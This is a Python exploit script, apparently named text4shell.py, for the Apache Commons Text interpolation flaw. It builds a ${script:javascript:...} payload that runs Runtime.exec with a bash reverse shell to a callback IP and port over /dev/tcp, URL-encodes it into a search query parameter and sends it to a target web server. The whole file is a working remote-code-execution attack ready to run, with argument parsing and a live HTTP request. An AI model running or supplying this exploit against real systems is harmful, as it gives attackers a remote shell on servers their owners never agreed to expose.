#!/usr/bin/env python3

import urllib.parse
import http.client
import sys
from urllib.parse import urlparse

def usage():
    print("Usage: python3 text4shell.py <target> <callback_ip> <callback_port> [target_port]")
    print("  <target> can be: 127.0.0.1 | 127.0.0.1:8080 | http://127.0.0.1:8080")
    print("Example: python3 text4shell.py 127.0.0.1 192.168.22.128 4444 8080")
    sys.exit(1)

if len(sys.argv) < 4:
    usage()

target      = sys.argv[1].strip()
callback_ip = sys.argv[2].strip()
callback_port = sys.argv[3].strip()

if not target:
    print("[-] Target host is empty", file=sys.stderr)
    sys.exit(1)

# --- Robustly parse the target: scheme://host:port  or  host:port  or  host ---
if "://" in target:
    parsed = urlparse(target)
    target_host = parsed.hostname
    target_port = parsed.port
else:
    # rsplit on ':' handles host:port; IPv6 literals like [::1]:8080 are also fine
    if target.startswith("[") and "]" in target:
        end = target.index("]")
        target_host = target[1:end]
        rest = target[end + 1:]
        target_port = int(rest[1:]) if rest.startswith(":") else None
    elif target.count(":") == 1:
        target_host, port_str = target.rsplit(":", 1)
        target_port = int(port_str)
    else:
        target_host = target
        target_port = None

# Fall back to explicit 4th argument or default 8080
if target_port is None:
    if len(sys.argv) >= 5:
        target_port = int(sys.argv[4])
    else:
        target_port = 8080

# --- Validate host resolves / is at least not obviously bad ---
if not target_host or target_host.startswith("http"):
    print(f"[-] Invalid target host parsed from '{target}': {target_host!r}", file=sys.stderr)
    sys.exit(1)

# --- Build payload ---
raw_payload = (
    f"${{script:javascript:var p=java.lang.Runtime.getRuntime().exec("
    f"['bash','-c','bash -c \\'exec bash -i >& /dev/tcp/{callback_ip}/{callback_port} 0>&1\\''])}}"
)

encoded_payload = urllib.parse.quote(raw_payload)
path = f"/search?query={encoded_payload}"   # adjust parameter name to match target

print(f"[!] Remember to modify the parameter according to your target")
print(f"[+] Target: http://{target_host}:{target_port}{path}")
print(f"[+] Payload (decoded): {raw_payload}")

# --- Host header must include port if it's not the default HTTP port ---
host_header = target_host if target_port == 80 else f"{target_host}:{target_port}"

conn = http.client.HTTPConnection(target_host, target_port, timeout=10)
try:
    #conn.request("POST", path, body="", headers={
    #    "Host": host_header,
    #    "Content-Type": "application/json",
    #    "Content-Length": "0"
    #})
    conn.request("GET", path, headers={
         "Host": host_header,
    })
    response = conn.getresponse()
    print(f"[+] Response Status: {response.status}")
    print(response.read().decode(errors="replace"))
finally:
    conn.close()
